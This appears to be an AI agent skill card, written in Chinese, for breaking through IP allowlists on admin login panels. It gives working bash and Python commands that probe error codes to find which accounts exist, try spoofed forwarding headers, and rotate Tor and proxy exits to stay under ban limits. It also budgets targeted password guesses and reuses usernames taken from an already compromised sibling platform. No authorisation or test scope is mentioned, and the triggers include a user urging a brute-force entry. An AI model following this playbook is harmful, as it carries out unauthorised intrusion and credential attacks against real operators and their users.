---
name: admin-egress-allowlist
aliases: ["提示IP不在白名单", "只有本地能打开后台", "您的IP已被禁止访问", "换个代理能不能进"]
description: >-
  后台出口白名单工序卡。触发：登录回「IP 不在白名单」/「您的 IP 已被禁止访问」/
  只有某国某省能打开，或用户催「换代理爆破进去」。产出：白名单模型判定（黑/白、边缘/应用、部署级/账号级）+ 出口预算表 + 能不能打穿的定论。
group: authz
chain_stage: ② 互联网资产权限·出口闸门
absorbed:
  - admin-gate-egress-budget
  - admin-ip-allowlist-triage
  - geo-allowlist-egress
version: 1.0.0
---

# 后台出口白名单（egress allowlist）

## 一、触发信号

- 登录/路由回 `您的 IP: x.x.x.x 已被禁止访问`、`不在访问白名单内`、`409 未知 IP`。
- 换国家、换服务商、换 Tor 都是同一段小 403 正文，而目标对真实用户明显在正常服务。
- 登录页能开，提交时回 `当前请求ip不允许访问`、`非法账号`、`请重新登录`。
- 用户催「爆破进去」「换个代理再试」——先算预算，再决定要不要花。

## 二、判据（四档，先分清「谁在拒绝」）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `egress-confirmed` | 两条之一：①错误体回显的我方出口 IP 与 `curl ifconfig.me` 完全一致（=服务端读真实 remote_addr，头伪造结构性失效）②同一路由同一时刻只换出口，`403 已被禁止` → `401 请先登录`（黑名单模型，IP 层已通） | 出口 IP + 两发对照 + 模型判定（白/黑） |
| `egress-unverified` | 只有 403 无正文，分不清边缘还是应用层 | 只进台账 |
| `egress-hint` | 错误码随**账号**变化（同出口：`400 账号或密码错误` vs `403 IP 禁止`）= 账号级白名单；或登录页回显 client IP | 账号 + 码 + 出口 |
| `false-positive` | 403 是 CDN 地域规则（换到允许国家就 200）；429 是速率限制；锁账号被当 IP 封；HTTP-only 代理无 CONNECT 被当目标挂了 | 记排除原因 |

硬门槛：**判定必须带一个变量对照**（出口 or 账号），只有单发 403 不下结论。

## 三、命令

### 3.1 一条请求定论（省掉两小时头部伪造）

```bash
export T=<TARGET>                       # https://admin.example.com/api/login
export U=<REAL_USER>                    # 确认真实存在的账号（见 §3.2 差分）
echo "my egress: $(curl -s -m 8 https://ifconfig.me)"
curl -s -m 10 -X POST -H 'Content-Type: application/json' \
  -d '{"username":"'"$U"'","password":"wrongpass1"}' "$T" | head -c 300; echo
```

错误体里的 IP = 我方出口 IP → 闸门读 `remote_addr`（或 nginx 已覆盖 `X-Real-IP`），**头伪造这条线到此结束**；再试 2–3 个头变体（`X-Forwarded-For`、`X-Real-IP`、`True-Client-IP`）即可收手。不回显 IP 只回 403 → 那是 Host/边缘白名单，转 `admin-panel-gate` §3.3/§3.5。

### 3.2 错误码差分（顺序 = 闸门顺序：参数 → 账号存在 → IP 白名单 → 密码）

```bash
for u in "" "$U" "definitely_not_exist_x9z"; do
  for p in "" "a" "wrongpass1"; do
    printf 'u=%-24s p=%-9s ' "${u:-<empty>}" "${p:-<empty>}"
    curl -s -m 10 -X POST -H 'Content-Type: application/json' \
      -d '{"username":"'"$u"'","password":"'"$p"'"}' "$T" | head -c 90; echo
  done
done
# 账号级白名单：同一出口，不同真实账号各打一枪
for u in admin finance kefu audit ops $U; do
  printf '%-10s ' "$u"
  curl -s -m 10 -X POST -H 'Content-Type: application/json' \
    -d '{"username":"'"$u"'","password":"wrongpass1"}' "$T" | head -c 90; echo
done
```

推论：`参数不能为空` 出现在 IP 检查之前 → 空密码永远过不去，别试「空密码绕过」；账号不存在会短路成通用「用户名或密码错误」，**不进 IP 检查**，所以拿不存在的账号永远看不到白名单错误；只有真实存在的账号才触发「不在白名单」——这两条同时构成账号存在性 oracle。回 `400 账号或密码错误` 的那批**已经越过 IP 闸门**，定向口令才值得花。

### 3.3 出口轮换与预算（免罚探针 + 同电路）

```bash
# 免罚探针：读接口不写封禁计数；先探，再决定这一发登录值不值
curl -s -o /dev/null -m 8 -w 'probe=%{http_code}\n' "$T/api/admin/public-config"
# 探针 + 登录必须同一条电路（keep-alive），否则探针走 A 出口、登录走 B 出口
python3 - <<'PY'
import os, requests
T = os.environ['T']; U = os.environ['U']
BASE = T.split('/api/')[0] if '/api/' in T else T.rstrip('/')
prox = {'http': 'socks5h://b1:x@127.0.0.1:9050', 'https': 'socks5h://b1:x@127.0.0.1:9050'}
s = requests.Session(); s.proxies = prox
print('exit:', s.get('https://api.ipify.org', timeout=20).text)
if s.get(BASE + '/api/admin/public-config', timeout=20).status_code == 200:
    r = s.post(T, json={'username': U, 'password': 'wrongpass1'}, timeout=20)
    print('login:', r.status_code, r.text[:160])
else:
    print('出口已脏，换用户名重建 Session，不要消耗登录配额')
PY
```

换出口：`IsolateSOCKSAuth` 开启时按 SOCKS **用户名**分电路，一个 Tor 进程就够——`b1:x` / `b2:x` 换标签即换出口；换完先 `GET https://api.ipify.org` 确认 IP 变了，没变就重建 Session 并带 `Connection: close`。

预算表（实测阶梯，同出口连打）：

| 第几发 | 响应 | 含义 |
|---|---|---|
| 1 | `400 账号或密码错误` | 唯一有效的一次密码校验 |
| 2 | `400 登录失败次数过多` | 封禁前摇 |
| 3 | `403 您的 IP 已被禁止访问` | 出口报废 |

叠加账号维度（`该账号登录失败次数过多`，**换出口照样锁**）后：每出口约 1 发、每账号每窗口约 5 发。这类目标不上字典；额度只花在高概率候选（品牌+年份、运营者昵称+年份、测试站/旧环境复用口令、上一轮泄露明文）。用户名候选从已拿下的兄弟平台后台 `/api/admin/admins` 里白拿，零成本。

### 3.4 信任头旁路的死路（试完就收，别再堆）

```bash
for h in 'X-Forwarded-For: 127.0.0.1' 'X-Real-IP: 127.0.0.1' 'True-Client-IP: 127.0.0.1' \
         'X-Client-IP: 127.0.0.1' 'Forwarded: for=127.0.0.1' 'X-Originating-IP: 127.0.0.1'; do
  printf '%-40s ' "$h"
  curl -s -m 8 -o /dev/null -w '%{http_code} %{size_download}B\n' -H "$h" -X POST \
    -H 'Content-Type: application/json' -d '{"username":"'"$U"'","password":"x"}' "$T"
done
```

判定：状态码与**字节数完全不变** = 头没被采信，这条线关闭（服务端取的是 TCP 对端）。`HTTP/1.0` 无 `Host` 头只在边缘 host-based 防火墙那层可能跳过检查，且**不改变应用层 remote_addr**；边缘过了之后照样撞 IP 白名单，别把它当应用层绕过。

### 3.5 地区白名单（geo）的证伪与出口

```bash
# 三个不同国家出口打同一 URL，比较正文 hash —— 一致 = 还没摸到应用层
for p in <PROXY_CN> <PROXY_SG> <PROXY_US>; do
  printf '%-22s ' "$p"
  curl -s -m 12 -x "http://$p" "https://<TARGET_HOST>/" | md5sum | cut -c1-8
done
# 国内住宅出口验真：只看省/ISP 那一行，baidu 200 不算证据
curl -s -m 12 -x http://<CN_PROXY> http://myip.ipip.net/
```

出口判据成对验：`baidu=200 且 target=2xx/3xx` 才进池；`baidu=200 且 target=000` 是被目标 WAF 烧掉的出口（**burned，不是 target down**）。可用池与统计落 `<VPS>` 的 `~/egress/pool.txt`，被烧的进黑名单不再重试；回调类探测用 `<COLLAB>` 免得污染出口。

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| 干净出口 + `401 请先登录` | 出口不是问题了，转凭据/闸门 | `admin-panel-gate` §3.4 |
| 账号级白名单，部分账号已过闸门 | 定向少量口令，不上字典 | `credential-attack`（严格限额） |
| 地区白名单成立 | 换同城住宅出口再打边缘 | `cn-proxy-pool` / 本卡 §3.5 |
| 边缘过了但 URL 规则 403（exit-independent） | 攻规则本身 | `admin-panel-gate` §3.3 |
| 兄弟域名池里一条不带白名单 | 换域名打同一后端 | `admin-console-discovery` |
| 结构性无效 | 转别的数据面，别继续烧出口 | `api-contract-mining` / `admin-console-postauth` |

## 五、常见假阴性

1. **拿不存在的账号测白名单**：账号不存在会短路，永远看不到「不在白名单」，于是误判「没有白名单」。
2. **空密码试「绕过」**：参数校验在 IP 检查之前，空值那发永远过不去。
3. **只用一个账号的 403 判「整站封了我 IP」**：白名单可以绑在账号上，同出口不同账号码不同；先打 3–5 个真实账号再下结论。
4. **换出口不看业务正文**：SOCKS 出口对任意端口都 ACK、随后断开，端口扫描全会"全开"；只有拿到真实协议字节才算通。
5. **把 `baidu=200` 当出口可用**：必须成对验 `baidu + target`。
6. **代理列表存着第二天用**：免费出口几分钟就换一批，抓完立刻验证、立刻打。
7. **没遍历 CDN 兄弟域名池就宣布无效**：同一后端走不同 CDN 时，静态白名单只挂在其中一条上。

## 六、清理与留痕

- 维护 `egress/burned.txt`（烧掉的出口）与 `egress/clean.txt`，同一出口不复用。
- 记录锁定的账号与窗口到期时间，不再复打；登录尝试与探针次数落表，别超预算。
- 住宅/办公出口用完即弃，不在同一 IP 上混跑扫描与登录。
- 报告只写：模型（黑/白）、闸门位置（边缘/应用/账号）、已取得的测绘结论、结构上走不通的原因一句话。
- 交付口径：「确认存在」≠「打穿」。先给能/不能，再给卡点机制，最后才是拿到了什么。

## 七、与相邻卡分工

- `admin-panel-gate`：闸门在中间件/路径/登录逻辑时归它。
- `cn-proxy-pool`：国内免费出口的抓取与验活工具面。
- `credential-attack`：确认能过 IP 层之后的凭据尝试（严格限额）。
- `admin-console-discovery`：换域名/兄弟域找另一条链路。
- `ip-ban-vs-waf-rule`：区分「IP 被封」与「WAF 规则命中」的取证。
